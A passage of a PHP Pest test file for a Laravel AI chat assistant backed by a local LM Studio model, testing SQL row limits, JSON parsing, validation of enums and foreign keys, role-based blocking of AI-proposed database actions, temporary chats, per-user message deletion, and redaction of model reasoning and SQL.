    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson($partialFailJson),
        // Retry call for broken_col
        makeChatCompletionJson('SELECT date AS day, SUM(total_price) AS total_dh FROM charges WHERE deleted_at IS NULL GROUP BY date ORDER BY date ASC'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseOk),
    ]);

    $res1 = $this->post('/api/ai/chat/stream', [
        'message' => 'Build 3 charts for suppliers, daily charges, and fixed overhead',
        'locale' => 'en',
    ]);
    $res1->assertStatus(200);
    $events1 = parseSseOutput($res1->streamedContent());
    $sql1 = collect($events1)->firstWhere('event', 'sql');
    $done1 = collect($events1)->firstWhere('event', 'done');

    expect($sql1['data']['error'])->toBeNull();
    expect($sql1['data']['datasetCount'])->toBe(3);
    expect(collect($sql1['data']['datasets'])->every(fn ($d) => $d['success'] === true))->toBeTrue();
    expect($done1['data']['charts'])->toHaveCount(3);

    // 2. If retry STILL fails, healthy datasets still render charts and report partial dataset error safely
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson($partialFailJson),
        makeChatCompletionJson('SELECT still_missing_column FROM charges WHERE deleted_at IS NULL'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseOk),
    ]);

    $res2 = $this->post('/api/ai/chat/stream', [
        'message' => 'Build 3 charts for suppliers, broken daily charges, and fixed overhead',
        'locale' => 'en',
    ]);
    $res2->assertStatus(200);
    $events2 = parseSseOutput($res2->streamedContent());
    $sql2 = collect($events2)->firstWhere('event', 'sql');
    $done2 = collect($events2)->firstWhere('event', 'done');

    expect($sql2['data']['error'])->toBeNull();
    expect($sql2['data']['dataFound'])->toBeTrue();
    $brokenDs = collect($done2['data']['metadata']['sqlDatasets'])->firstWhere('key', 'broken_col');
    expect($brokenDs['success'])->toBeFalse();
    expect($brokenDs['error'])->not->toBeNull();
    expect($done2['data']['charts'])->toHaveCount(2);
});

test('preserves parenthesized LIMIT and UNION ALL in AiDatabaseService::enforceRowLimit and hardens LMStudioService edge cases', function () {
    /** @var AiDatabaseService $aiDb */
    $aiDb = app(AiDatabaseService::class);

    // 1. Parenthesized single query already ending in LIMIT N) stays intact
    $parenSingle = '(SELECT id, total_price FROM charges WHERE deleted_at IS NULL LIMIT 10)';
    expect($aiDb->enforceRowLimit($parenSingle))->toBe($parenSingle);

    // 2. Parenthesized UNION ALL query ending in LIMIT N) does NOT get corrupted with trailing LIMIT 200
    $parenUnion = "(SELECT 'charge' AS kind, id FROM charges WHERE deleted_at IS NULL LIMIT 5)\nUNION ALL\n(SELECT 'static' AS kind, id FROM static_charges WHERE deleted_at IS NULL LIMIT 5)";
    expect($aiDb->enforceRowLimit($parenUnion))->toBe($parenUnion);

    // 3. Unbounded outer-parenthesized query unwraps outer () cleanly and adds LIMIT 200
    $unboundedParen = '(SELECT id, total_price FROM charges WHERE deleted_at IS NULL)';
    expect($aiDb->enforceRowLimit($unboundedParen))
        ->toBe('SELECT id, total_price FROM charges WHERE deleted_at IS NULL LIMIT 200');

    // 4. LMStudioService::decodeJsonObject ignores trailing prose with stray braces
    $lm = new LMStudioService(null, 'http://192.168.1.160:1234', 'qwen/qwen3.8-27b');
    $noisy = "Sure! Here are your queries:\n{\"queries\":[{\"key\":\"q1\",\"sql\":\"SELECT '{ok}' AS val\"}]}\nTrailing commentary with {unbalanced brace} and } junk.";
    $decoded = $lm->decodeJsonObject($noisy);
    expect($decoded)->toBeArray();
    expect($decoded['queries'][0]['key'])->toBe('q1');

    // 5. LMStudioService remembers reasoning_effort HTTP 400 rejection and skips sending it on subsequent calls
    $history = [];
    $lmCached = bindMockedLmStudio([
        new PsrResponse(400, ['Content-Type' => 'application/json'], json_encode(['error' => 'Unrecognized field: reasoning_effort'])),
        makeChatCompletionJson('First fallback ok'),
        makeChatCompletionJson('Second skips reasoning_effort'),
    ], $history);

    $first = $lmCached->chat([['role' => 'user', 'content' => 'Ping 1']], ['reasoning_effort' => 'high']);
    $second = $lmCached->chat([['role' => 'user', 'content' => 'Ping 2']], ['reasoning_effort' => 'high']);

    expect($first['content'])->toBe('First fallback ok');
    expect($second['content'])->toBe('Second skips reasoning_effort');
    $req0Body = json_decode((string) $history[0]['request']->getBody(), true);
    $req1Body = json_decode((string) $history[1]['request']->getBody(), true);
    $req2Body = json_decode((string) $history[2]['request']->getBody(), true);
    expect($req0Body)->toHaveKey('reasoning_effort');
    expect($req1Body)->not->toHaveKey('reasoning_effort');
    expect($req2Body)->not->toHaveKey('reasoning_effort');
});

test('normalizes fortnight_activities enum alias first to Q1 with valid FK IDs and executes transactionally', function () {
    Event::fake([ModelChanged::class]);

    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $workforce = Workforce::create([
        'full_name' => 'Hassan Ouali',
        'matricule' => 'WF-FA-001',
        'sex' => 'male',
        'daily_price' => 120.00,
    ]);
    $section = Section::create([
        'name' => 'Filetage Sardine',
        'daily_price' => 135.00,
    ]);

    /** @var AiDatabaseService $aiDb */
    $aiDb = app(AiDatabaseService::class);
    $schemaCtx = $aiDb->getCrudSchemaContext(['fortnight_activities']);
    expect($schemaCtx)->toContain("enum('Q1','Q2')");
    expect($schemaCtx)->toContain((string) $workforce->id);

    $res = $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'insert',
            'table' => 'fortnight_activities',
            'summary' => 'Insert Q1 fortnight activity',
            'records' => [
                [
                    'workforce_id' => $workforce->id,
                    'section_id' => $section->id,
                    'date' => '2026-11-05',
                    'fortnight_period' => 'first',
                    'price' => 135.00,
                    'is_fixed_price' => false,
                ],
            ],
        ],
    ]);

    $res->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('action', 'insert')
        ->assertJsonPath('table', 'fortnight_activities')
        ->assertJsonPath('affected_count', 1);

    $recordId = (int) $res->json('record_id');
    $saved = FortnightActivity::find($recordId);
    expect($saved)->not->toBeNull();
    expect($saved->fortnight_period)->toBe('Q1');
    expect((int) $saved->workforce_id)->toBe($workforce->id);
    expect((int) $saved->section_id)->toBe($section->id);
    expect(AuditLog::where('auditable_type', 'FortnightActivity')->where('auditable_id', $recordId)->where('action', 'created')->exists())->toBeTrue();

    Event::assertDispatched(ModelChanged::class, function (ModelChanged $e) use ($recordId) {
        return $e->model === 'FortnightActivity' && $e->action === 'created' && $e->recordId === $recordId;
    });
});

test('rejects invalid enums and nonexistent foreign keys pre-execution and syncs failed action errors to ChatMessage', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $workforce = Workforce::create([
        'full_name' => 'Karim Benali',
        'matricule' => 'WF-FA-002',
        'sex' => 'male',
        'daily_price' => 110.00,
    ]);
    $section = Section::create([
        'name' => 'Congélation',
        'daily_price' => 125.00,
    ]);

    /** @var AiDatabaseService $aiDb */
    $aiDb = app(AiDatabaseService::class);

    // 1. Invalid ENUM fails validateCrudProposal before confirmation
    $badEnumValidation = $aiDb->validateCrudProposal($admin, [
        'type' => 'insert',
        'table' => 'fortnight_activities',
        'records' => [[
            'workforce_id' => $workforce->id,
            'section_id' => $section->id,
            'date' => '2026-11-05',
            'fortnight_period' => 'invalid_xyz',
            'price' => 125.00,
        ]],
    ]);
    expect($badEnumValidation['valid'])->toBeFalse();
    expect($badEnumValidation['permission_denied'])->toBeFalse();
    expect($badEnumValidation['error'])->toContain('invalid_xyz');
    expect($badEnumValidation['error'])->toContain('Q1');

    // 2. Non-existent FK ID fails validateCrudProposal before confirmation
    $badFkValidation = $aiDb->validateCrudProposal($admin, [
        'type' => 'insert',
        'table' => 'fortnight_activities',
        'records' => [[
            'workforce_id' => 999999,
            'section_id' => $section->id,
            'date' => '2026-11-05',
            'fortnight_period' => 'Q1',
            'price' => 125.00,
        ]],
    ]);
    expect($badFkValidation['valid'])->toBeFalse();
    expect($badFkValidation['permission_denied'])->toBeFalse();
    expect($badFkValidation['error'])->toContain('999999');

    // 3. Direct execute returns 422 and persists BOTH action.error and action.execution_result on ChatMessage
    $conv = ChatConversation::create(['user_id' => $admin->id, 'title' => 'Failed Action Card Test']);
    $msg = ChatMessage::create([
        'user_id' => $admin->id,
        'conversation_id' => $conv->id,
        'role' => ChatMessage::ROLE_AGENT,
        'text' => 'Action ready',
        'metadata' => [
            'action' => [
                'type' => 'insert',
                'table' => 'fortnight_activities',
                'status' => 'pending',
                'records' => [[
                    'workforce_id' => $workforce->id,
                    'section_id' => $section->id,
                    'date' => '2026-11-05',
                    'fortnight_period' => 'invalid_xyz',
                    'price' => 125.00,
                ]],
            ],
        ],
    ]);

    $execRes = $this->postJson('/api/ai/actions/execute', [
        'message_id' => $msg->id,
        'action' => $msg->metadata['action'],
    ]);

    $execRes->assertStatus(422)
        ->assertJsonPath('success', false)
        ->assertJsonPath('permission_denied', false);

    $msg->refresh();
    $savedAction = $msg->metadata['action'] ?? [];
    expect($savedAction['status'])->toBe('failed');
    expect($savedAction['error'])->not->toBeEmpty();
    expect($savedAction['execution_result']['success'])->toBeFalse();
    expect($savedAction['execution_result']['error'])->not->toBeEmpty();
});

test('validates enums and foreign keys universally across workforces, order_transfers, and supplier_payments', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    /** @var AiDatabaseService $aiDb */
    $aiDb = app(AiDatabaseService::class);

    // 1. workforces.sex: case-insensitive 'MALE' -> 'male' valid, 'alien' rejected
    $okSex = $aiDb->validateCrudProposal($admin, [
        'type' => 'insert',
        'table' => 'workforces',
        'records' => [[
            'full_name' => 'Youssef Amrani',
            'matricule' => 'WF-ENUM-01',
            'sex' => 'MALE',
            'daily_price' => 100,
        ]],
    ]);
    expect($okSex['valid'])->toBeTrue();
    expect($okSex['normalized']['records'][0]['sex'])->toBe('male');

    $badSex = $aiDb->validateCrudProposal($admin, [
        'type' => 'insert',
        'table' => 'workforces',
        'records' => [[
            'full_name' => 'Youssef Amrani',
            'matricule' => 'WF-ENUM-02',
            'sex' => 'alien',
        ]],
    ]);
    expect($badSex['valid'])->toBeFalse();
    expect($badSex['error'])->toContain('alien');

    // 2. order_transfers.currency: lowercase 'mad' -> 'MAD', invalid 'BTC' rejected
    $okCurrency = $aiDb->validateCrudProposal($admin, [
        'type' => 'insert',
        'table' => 'order_transfers',
        'records' => [[
            'transfer_number' => 'OT-2026-001',
            'date' => '2026-11-10',
            'amount' => 5000,
            'currency' => 'mad',
        ]],
    ]);
    expect($okCurrency['valid'])->toBeTrue();
    expect($okCurrency['normalized']['records'][0]['currency'])->toBe('MAD');

    $badCurrency = $aiDb->validateCrudProposal($admin, [
        'type' => 'insert',
        'table' => 'order_transfers',
        'records' => [[
            'transfer_number' => 'OT-2026-002',
            'date' => '2026-11-10',
            'amount' => 5000,
            'currency' => 'BTC',
        ]],
    ]);
    expect($badCurrency['valid'])->toBeFalse();
    expect($badCurrency['error'])->toContain('BTC');

    // 3. supplier_payments: invalid payment_type and nonexistent supplier_id rejected
    $supplier = Supplier::create(['name' => 'Atlantique Pêche']);
    $badPayType = $aiDb->validateCrudProposal($admin, [
        'type' => 'insert',
        'table' => 'supplier_payments',
        'records' => [[
            'supplier_id' => $supplier->id,
            'amount' => 2500,
            'date' => '2026-11-10',
            'payment_type' => 'crypto',
        ]],
    ]);
    expect($badPayType['valid'])->toBeFalse();
    expect($badPayType['error'])->toContain('crypto');

    $badSupplierFk = $aiDb->validateCrudProposal($admin, [
        'type' => 'insert',
        'table' => 'supplier_payments',
        'records' => [[
            'supplier_id' => 888888,
            'amount' => 2500,
            'date' => '2026-11-10',
            'payment_type' => 'cash',
        ]],
    ]);
    expect($badSupplierFk['valid'])->toBeFalse();
    expect($badSupplierFk['error'])->toContain('888888');
});

test('enforces strict role RBAC permissions across chat stream, non-stream chat, and executeAction even with legacy allowed_ai_crud entries', function () {
    $workforce = Workforce::create([
        'full_name' => 'Rachid Tazi',
        'matricule' => 'WF-RBAC-01',
        'sex' => 'male',
        'daily_price' => 140.00,
    ]);
    $section = Section::create([
        'name' => 'Triage',
        'daily_price' => 140.00,
    ]);

    // 1. Authorized non-super-admin WITH Role permission (workforce.fortnight) and allowed_ai_crud = null succeeds
    $hrRole = Role::create([
        'name' => 'HR Manager',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'workforce.view', 'workforce.fortnight'],
    ]);
    $hrUser = User::factory()->create([
        'role_id' => $hrRole->id,
        'is_active' => true,
    ]);
    // Simulate production nullable allowed_ai_crud = null profile (governed purely by Role RBAC)
    $hrUser->allowed_ai_crud = null;
    Sanctum::actingAs($hrUser);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'insert',
            'table' => 'fortnight_activities',
            'summary' => 'Add fortnight activity for Rachid Tazi',
            'records' => [[
                'workforce_id' => $workforce->id,
                'section_id' => $section->id,
                'date' => '2026-11-08',
                'fortnight_period' => 'Q1',
                'price' => 140.00,
            ]],
        ])),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], buildSseStreamBody([
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Prepared fortnight activity record for confirmation.']]]],
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
        ])),
    ]);

    $hrStream = $this->post('/api/ai/chat/stream', [
        'message' => 'Create a fortnight activity in fortnight_activities for Rachid Tazi on 2026-11-08',
        'locale' => 'en',
    ]);
    $hrStream->assertStatus(200);
    $hrEvents = parseSseOutput($hrStream->streamedContent());
    $hrAction = collect($hrEvents)->firstWhere('event', 'action');

    expect($hrAction['data']['valid'])->toBeTrue();
    expect($hrAction['data']['status'])->toBe('pending');
    expect($hrAction['data']['permission_denied'])->toBeFalse();

    $this->postJson('/api/ai/actions/execute', [
        'action' => $hrAction['data'],
    ])->assertOk()->assertJsonPath('success', true)->assertJsonPath('affected_count', 1);

    // 2. Unauthorized user WITHOUT workforce.fortnight Role permission (EVEN WITH legacy allowed_ai_crud!) is blocked cleanly
    $viewerRole = Role::create([
        'name' => 'Viewer',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'charges.view', 'workforce.view'],
    ]);
    $viewerWithLegacyBypass = User::factory()->create([
        'role_id' => $viewerRole->id,
        'is_active' => true,
        'allowed_ai_crud' => [
            'FortnightActivity' => ['create', 'update', 'delete'],
            'Charge' => ['create', 'update', 'delete'],
        ],
    ]);
    Sanctum::actingAs($viewerWithLegacyBypass);

    $history = [];
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'insert',
            'table' => 'fortnight_activities',
            'summary' => 'Insert fortnight activity',
            'records' => [[
                'workforce_id' => $workforce->id,
                'section_id' => $section->id,
                'date' => '2026-11-08',
                'fortnight_period' => 'Q1',
                'price' => 140.00,
            ]],
        ])),
    ], $history);

    $viewerStream = $this->post('/api/ai/chat/stream', [
        'message' => 'Ajoute une activité fortnight dans fortnight_activities pour Rachid Tazi',
        'locale' => 'fr',
    ]);
    $viewerStream->assertStatus(200);
    $viewerEvents = parseSseOutput($viewerStream->streamedContent());
    $viewerAction = collect($viewerEvents)->firstWhere('event', 'action');
    $viewerDone = collect($viewerEvents)->firstWhere('event', 'done');

    // Only 2 HTTP calls (/v1/models + CRUD intent classifier) -> zero SQL/synthesis hallucination calls
    expect($history)->toHaveCount(2);
    expect(collect($viewerEvents)->firstWhere('event', 'sql'))->toBeNull();

    expect($viewerAction['data']['valid'])->toBeFalse();
    expect($viewerAction['data']['status'])->toBe('unauthorized');
    expect($viewerAction['data']['permission_denied'])->toBeTrue();
    expect($viewerAction['data']['requires_confirmation'])->toBeFalse();
    expect($viewerAction['data']['required_permission'])->toBe('workforce.fortnight');
    expect($viewerAction['data']['role_name'])->toBe('Viewer');
    expect($viewerAction['data']['records'])->toBe([]);

    expect($viewerDone['data']['answer'])->toContain('Viewer');
    expect($viewerDone['data']['answer'])->toContain('workforce.fortnight');
    expect($viewerDone['data']['metadata']['action']['status'])->toBe('unauthorized');

    // Non-streaming /api/ai/chat enforces exact same RBAC refusal
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'delete',
            'table' => 'charges',
            'where' => ['id' => 1],
        ])),
    ]);
    $this->postJson('/api/ai/chat', [
        'message' => 'Delete charge 1 from charges table',
        'locale' => 'en',
    ])->assertOk()
        ->assertJsonPath('action.status', 'unauthorized')
        ->assertJsonPath('action.permission_denied', true)
        ->assertJsonPath('action.required_permission', 'charges.delete')
        ->assertJsonPath('action.role_name', 'Viewer');

    // Direct /api/ai/actions/execute returns 403 and updates saved ChatMessage cleanly
    $savedAgentMsgId = $viewerDone['data']['message']['id'];
    $forbiddenExec = $this->postJson('/api/ai/actions/execute', [
        'message_id' => $savedAgentMsgId,
        'locale' => 'fr',
        'action' => [
            'type' => 'insert',
            'table' => 'fortnight_activities',
            'records' => [[
                'workforce_id' => $workforce->id,
                'section_id' => $section->id,
                'date' => '2026-11-08',
                'fortnight_period' => 'Q1',
                'price' => 140.00,
            ]],
        ],
    ]);

    $forbiddenExec->assertStatus(403)
        ->assertJsonPath('success', false)
        ->assertJsonPath('permission_denied', true)
        ->assertJsonPath('required_permission', 'workforce.fortnight')
        ->assertJsonPath('role_name', 'Viewer');

    $reloaded = ChatMessage::find($savedAgentMsgId);
    expect($reloaded->metadata['action']['status'])->toBe('unauthorized');
    expect($reloaded->metadata['action']['permission_denied'])->toBeTrue();
    expect($reloaded->metadata['action']['error'])->toContain('workforce.fortnight');
});

test('supports temporary chat mode across stream, non-stream chat, history injection, and unauthorized CRUD without DB persistence', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    // 1. Streaming temporary chat injects client history cleanly and writes zero DB rows
    $history = [];
    $sseTemp = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Temporary reply following prior turn cleanly.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT 1 AS no_db_query_needed'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseTemp),
    ], $history);

    $streamRes = $this->post('/api/ai/chat/stream', [
        'message' => 'What was that previous figure?',
        'temporary' => true,
        'reply_to_id' => 'tmp-101',
        'history' => [
            ['role' => 'user', 'text' => 'Compare November charges'],
            ['role' => 'agent', 'text' => 'November charges totaled 50 000 DH.'],
        ],
        'locale' => 'en',
    ]);

    $streamRes->assertStatus(200);
    $events = parseSseOutput($streamRes->streamedContent());
    $meta = collect($events)->firstWhere('event', 'meta');
    $done = collect($events)->firstWhere('event', 'done');

    expect($meta['data']['temporary'])->toBeTrue();
    expect($meta['data']['conversation_id'])->toBeNull();
    expect($meta['data']['user_message_id'])->toBeNull();

    expect($done['data']['temporary'])->toBeTrue();
    expect($done['data']['conversation_id'])->toBeNull();
    expect($done['data']['message']['id'])->toBeNull();
    expect($done['data']['message']['temporary'])->toBeTrue();
    expect($done['data']['answer'])->toContain('Temporary reply');

    // Verify client history was passed to LM Studio synthesis call
    $lmPayload = json_decode((string) $history[2]['request']->getBody(), true);
    $lmContents = collect($lmPayload['messages'])->pluck('content')->implode("\n");
    expect($lmContents)->toContain('Compare November charges');
    expect($lmContents)->toContain('November charges totaled 50 000 DH.');

    // 2. Non-stream /api/ai/chat in temporary mode writes zero DB rows
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT 1 AS no_db_query_needed'),
        makeChatCompletionJson('Non-stream temporary answer.'),
    ]);

    $this->postJson('/api/ai/chat', [
        'message' => 'Hello temporary non-stream',
        'temporary' => true,
        'locale' => 'en',
    ])->assertOk()
        ->assertJsonPath('temporary', true)
        ->assertJsonPath('conversation_id', null)
        ->assertJsonPath('message.id', null)
        ->assertJsonPath('answer', 'Non-stream temporary answer.');

    // 3. Temporary chat CRUD confirmation with message_id = null succeeds without chat DB writes
    $this->postJson('/api/ai/actions/execute', [
        'message_id' => null,
        'action' => [
            'type' => 'insert',
            'table' => 'static_charges',
            'records' => [[
                'name_fr' => 'Temp Static Charge',
                'amount' => 500,
                'date_range_type' => 'ongoing',
                'is_active' => true,
            ]],
        ],
    ])->assertOk()->assertJsonPath('success', true);

    // 4. Unauthorized CRUD attempt in temporary mode refuses cleanly and still writes zero chat DB rows
    $viewerRole = Role::create(['name' => 'ViewerTemp', 'is_super_admin' => false, 'permissions' => ['ai_prompt.view']]);
    $viewer = User::factory()->create(['role_id' => $viewerRole->id, 'is_active' => true]);
    Sanctum::actingAs($viewer);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'delete',
            'table' => 'charges',
            'where' => ['id' => 1],
        ])),
    ]);

    $deniedTemp = $this->post('/api/ai/chat/stream', [
        'message' => 'Delete charge 1 from charges',
        'temporary' => true,
        'locale' => 'en',
    ]);
    $deniedTemp->assertStatus(200);
    $deniedEvents = parseSseOutput($deniedTemp->streamedContent());
    $deniedDone = collect($deniedEvents)->firstWhere('event', 'done');
    expect($deniedDone['data']['temporary'])->toBeTrue();
    expect($deniedDone['data']['conversation_id'])->toBeNull();
    expect($deniedDone['data']['action']['status'])->toBe('unauthorized');

    // Assert zero chat conversations & zero chat messages created anywhere
    expect(ChatConversation::count())->toBe(0);
    expect(ChatMessage::count())->toBe(0);

    Sanctum::actingAs($admin);
    $this->getJson('/api/ai/conversations')
        ->assertOk()
        ->assertJsonCount(0, 'conversations');
});

test('deletes user and agent messages individually via DELETE /api/ai/messages/{id} with Rule 5 snackbar and ModelChanged', function () {
    Event::fake([ModelChanged::class]);

    $admin = $this->createAdminUser();
    $otherUser = User::factory()->create(['role_id' => $admin->role_id, 'is_active' => true]);
    Sanctum::actingAs($admin);

    $conv = ChatConversation::create(['user_id' => $admin->id, 'title' => 'Delete Message Audit']);
    $userMsg = ChatMessage::create([
        'user_id' => $admin->id,
        'conversation_id' => $conv->id,
        'role' => ChatMessage::ROLE_USER,
        'text' => 'User prompt to delete',
    ]);
    $agentMsg = ChatMessage::create([
        'user_id' => $admin->id,
        'conversation_id' => $conv->id,
        'role' => ChatMessage::ROLE_AGENT,
        'text' => 'Agent reply pointing to user msg',
        'reply_to_id' => $userMsg->id,
    ]);

    $otherConv = ChatConversation::create(['user_id' => $otherUser->id, 'title' => 'Other Conv']);
    $otherMsg = ChatMessage::create([
        'user_id' => $otherUser->id,
        'conversation_id' => $otherConv->id,
        'role' => ChatMessage::ROLE_USER,
        'text' => 'Private prompt',
    ]);

    // 1. Cannot delete another user's message
    $this->deleteJson("/api/ai/messages/{$otherMsg->id}")
        ->assertStatus(404)
        ->assertJsonPath('success', false);
    expect(ChatMessage::find($otherMsg->id))->not->toBeNull();

    // 2. Delete user message (role === 'user') -> detaches child reply_to_id cleanly & returns Rule 5 snackbar
    $delUser = $this->deleteJson("/api/ai/messages/{$userMsg->id}");
    $delUser->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('deleted_id', $userMsg->id)
        ->assertJsonPath('conversation_id', $conv->id)
        ->assertJsonPath('affected_count', 1)
        ->assertJsonPath('snackbar.show', true)
        ->assertJsonPath('snackbar.action', 'delete')
        ->assertJsonPath('snackbar.broadcast_action', 'deleted')
        ->assertJsonPath('snackbar.model', 'ChatMessage')
        ->assertJsonPath('snackbar.affected_count', 1);

    expect(ChatMessage::find($userMsg->id))->toBeNull();
    expect(ChatMessage::withTrashed()->find($userMsg->id))->not->toBeNull();
    expect(ChatMessage::find($agentMsg->id)?->reply_to_id)->toBeNull();

    Event::assertDispatched(ModelChanged::class, function (ModelChanged $e) use ($userMsg) {
        return $e->model === 'ChatMessage'
            && $e->action === 'deleted'
            && $e->recordId === $userMsg->id
            && ($e->recordData['message_ids'][0] ?? null) === $userMsg->id;
    });

    // 3. Delete agent message too
    $this->deleteJson("/api/ai/messages/{$agentMsg->id}")
        ->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('deleted_id', $agentMsg->id);
    expect(ChatMessage::find($agentMsg->id))->toBeNull();
});

test('bulk deletes mixed user and agent messages via POST bulk-delete and DELETE messages with isolation and Rule 5 snackbar', function () {
    Event::fake([ModelChanged::class]);

    $admin = $this->createAdminUser();
    $otherUser = User::factory()->create(['role_id' => $admin->role_id, 'is_active' => true]);
    Sanctum::actingAs($admin);

    $conv = ChatConversation::create(['user_id' => $admin->id, 'title' => 'Bulk Delete Audit']);
    $u1 = ChatMessage::create(['user_id' => $admin->id, 'conversation_id' => $conv->id, 'role' => ChatMessage::ROLE_USER, 'text' => 'U1']);
    $a1 = ChatMessage::create(['user_id' => $admin->id, 'conversation_id' => $conv->id, 'role' => ChatMessage::ROLE_AGENT, 'text' => 'A1', 'reply_to_id' => $u1->id]);
    $u2 = ChatMessage::create(['user_id' => $admin->id, 'conversation_id' => $conv->id, 'role' => ChatMessage::ROLE_USER, 'text' => 'U2']);
    $a2 = ChatMessage::create(['user_id' => $admin->id, 'conversation_id' => $conv->id, 'role' => ChatMessage::ROLE_AGENT, 'text' => 'A2', 'reply_to_id' => $u2->id]);

    $otherConv = ChatConversation::create(['user_id' => $otherUser->id, 'title' => 'Other']);
    $otherMsg = ChatMessage::create(['user_id' => $otherUser->id, 'conversation_id' => $otherConv->id, 'role' => ChatMessage::ROLE_USER, 'text' => 'Other User Msg']);

    // 1. POST /api/ai/messages/bulk-delete ignores another user's ID while deleting own IDs
    $bulkRes = $this->postJson('/api/ai/messages/bulk-delete', [
        'ids' => [$u1->id, $a1->id, $otherMsg->id],
        'conversation_id' => $conv->id,
    ]);

    $bulkRes->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('affected_count', 2)
        ->assertJsonPath('snackbar.show', true)
        ->assertJsonPath('snackbar.action', 'delete')
        ->assertJsonPath('snackbar.model', 'ChatMessage')
        ->assertJsonPath('snackbar.affected_count', 2);

    expect($bulkRes->json('deleted_ids'))->toBe([$u1->id, $a1->id]);
    expect(ChatMessage::find($u1->id))->toBeNull();
    expect(ChatMessage::find($a1->id))->toBeNull();
    expect(ChatMessage::find($otherMsg->id))->not->toBeNull();
    expect(ChatMessage::find($u2->id))->not->toBeNull();

    Event::assertDispatched(ModelChanged::class, function (ModelChanged $e) use ($u1, $a1) {
        return $e->model === 'ChatMessage'
            && $e->action === 'deleted'
            && ($e->recordData['action'] ?? '') === 'bulk_delete'
            && ($e->recordData['message_ids'] ?? []) === [$u1->id, $a1->id]
            && ($e->recordData['affected_count'] ?? 0) === 2;
    });

    // 2. DELETE /api/ai/messages deletes remaining pair
    $delRes = $this->deleteJson('/api/ai/messages', [
        'ids' => [$u2->id, $a2->id],
    ]);

    $delRes->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('affected_count', 2);
    expect(ChatMessage::find($u2->id))->toBeNull();
    expect(ChatMessage::find($a2->id))->toBeNull();

    // 3. Nonexistent IDs return clean 404
    $this->postJson('/api/ai/messages/bulk-delete', [
        'ids' => [999999],
    ])->assertStatus(404)->assertJsonPath('success', false);
});

test('defines ai.view_thinking and ai.view_sql permissions unchecked by default for non-super-admins', function () {
    expect(Role::allPermissionKeys())->toContain('ai.view_thinking', 'ai.view_sql');
    expect(Role::permissionGroups()['ai_prompt'] ?? [])
        ->toBe(['ai_prompt.view', 'ai.select_model', 'ai.view_thinking', 'ai.view_sql']);

    $defaultRole = Role::create([
        'name' => 'Standard Operator',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view', 'charges.view'],
    ]);
    $user = User::factory()->create(['role_id' => $defaultRole->id, 'is_active' => true]);

    expect($defaultRole->hasPermission('ai.view_thinking'))->toBeFalse();
    expect($defaultRole->hasPermission('ai.view_sql'))->toBeFalse();
    expect($user->canViewAIThinking())->toBeFalse();
    expect($user->canViewAISql())->toBeFalse();
    expect($user->toArray()['can_view_ai_thinking'])->toBeFalse();
    expect($user->toArray()['can_view_ai_sql'])->toBeFalse();

    $admin = $this->createAdminUser();
    expect($admin->canViewAIThinking())->toBeTrue();
    expect($admin->canViewAISql())->toBeTrue();
    expect($admin->toArray()['can_view_ai_thinking'])->toBeTrue();
    expect($admin->toArray()['can_view_ai_sql'])->toBeTrue();
});

test('redacts AI thinking and SQL details across stream, non-stream chat, history, and export when role lacks permissions', function () {
    $cat = ChargeCategory::create(['name' => 'Congelé', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Dakhla Pecherie']);
    Charge::create([
        'date' => '2026-11-20',
        'charge_category_id' => $cat->id,
        'supplier_id' => $sup->id,
        'total_price' => 12000.00,
        'total_weight' => 1000.00,
    ]);

    $basicRole = Role::create([
        'name' => 'Basic AI Viewer',
        'is_super_admin' => false,
        'permissions' => ['ai_prompt.view'],
    ]);
    $basicUser = User::factory()->create(['role_id' => $basicRole->id, 'is_active' => true]);
    Sanctum::actingAs($basicUser);

    // 1. /api/ai/models exposes capability flags
    bindMockedLmStudio([makeModelsResponse()]);
    $this->getJson('/api/ai/models')
        ->assertOk()
        ->assertJsonPath('can_view_thinking', false)
        ->assertJsonPath('can_view_sql', false);

    // 2. /api/ai/chat/stream executes internal SQL & answer cleanly while redacting thinking & sql over SSE
    $sseGrounded = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['reasoning_content' => 'Secret chain of thought reasoning steps']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Total Dakhla charges: **12 000.00 DH**.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);
